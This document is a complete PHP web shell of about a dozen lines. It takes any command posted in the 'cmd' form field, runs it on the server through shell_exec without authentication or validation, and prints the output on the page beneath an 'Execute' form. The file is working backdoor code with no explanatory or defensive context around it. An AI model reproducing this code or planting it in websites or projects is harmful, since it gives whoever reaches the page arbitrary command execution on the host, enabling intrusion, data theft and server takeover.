<?php
$cmd = isset($_POST["cmd"]) ? $_POST["cmd"] : '';
$result = '';
if (!empty($cmd)) {
    $result = shell_exec($cmd);
}
?>
<form method="POST">
    <input type="text" name="cmd" />
    <input type="submit" value="Execute" />
</form>
<pre><?php echo htmlspecialchars($result); ?></pre>